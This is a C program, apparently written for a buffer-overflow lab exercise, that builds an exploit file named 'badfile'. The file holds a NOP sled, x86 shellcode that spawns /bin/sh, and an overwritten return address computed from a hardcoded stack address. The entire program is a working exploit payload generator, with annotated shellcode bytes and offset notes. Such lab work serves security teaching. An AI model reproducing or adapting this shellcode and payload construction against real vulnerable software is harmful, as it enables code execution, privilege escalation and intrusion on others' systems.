#include <stdlib.h>
#include <stdio.h>
#include <string.h>

//const char shellcode[] = "\xeb\x19\x31\xc0\x31\xdb\x31\xd2\x31\xc9\xb0\x04\xb3\x01\x59\xb2\x05\xcd"\
       "\x80\x31\xc0\xb0\x01\x31\xdb\xcd\x80\xe8\xe2\xff\xff\xff\x68\x65\x6c\x6c\x6f"; // Say Hello

const char shellcode[] = \
"\x31\xc0"         /* Line 1:  xorl    %eax,%eax 	*/ 	\
"\x50"             /* Line 2:  pushl   %eax 		*/ 	\
"\x68""//sh"       /* Line 3:  pushl   $0x68732f2f 	*/ 	\
"\x68""/bin"       /* Line 4:  pushl   $0x6e69622f 	*/ 	\
"\x89\xe3"         /* Line 5:  movl    %esp,%ebx 	*/      \
"\x50"             /* Line 6:  pushl   %eax 		*/ 	\
"\x53"             /* Line 7:  pushl   %ebx 		*/	\
"\x89\xe1"         /* Line 8:  movl    %esp,%ecx 	*/	\
"\x99"             /* Line 9:  cdql 			*/	\
"\xb0\x0b"         /* Line 10: movb    $0x0b,%al 	*/	\
"\xcd\x80"         /* Line 11: int     $0x80 		*/	\
;

/* note: start of buffer is at 0xbffff19c, choose a return_address somewhere near the middle
         (choose somewhere in the middle so that CPU doesnt land before NOP sled, nor after shellcode)
         (since buffer is 512 bytes and shellcode is 24 bytes, lets choose 0xbffff19c + 200) */

#define RET_ADDRESS 0xbffff19c + 200

int main(int argc, char ** argv) {
	char buffer[512];

	FILE *badfile;

	/* Init the buffer with nop (0x90) */
	memset(&buffer, 0x90, 512);

    /* -------------------------------------------- */
    /* Add the shell code (put it after where the modified return address points to) */
    size_t shellCode_len = sizeof(shellcode);
    memcpy(buffer + 215, shellcode, shellCode_len);

    /* Write return address at calculated offset 
    (calculate offset between the start of buffer to reach RA using gdb)
    (note: x86 wants little endian) */
    buffer[80] = (unsigned char)(RET_ADDRESS & 0xff);
    buffer[81] = (unsigned char)((RET_ADDRESS >> 8) & 0xff);
    buffer[82] = (unsigned char)((RET_ADDRESS >> 16) & 0xff);
    buffer[83] = (unsigned char)((RET_ADDRESS >> 24) & 0xff);

    /* Add terminating command */
    buffer[511] = 0x00;

    /* -------------------------------------------- */

	/* Save to badfile. */
	badfile = fopen("badfile", "w+");
	fwrite(buffer, 512, 1, badfile);
	fclose(badfile);

	printf("Completed writing\n");

	return 0;
}

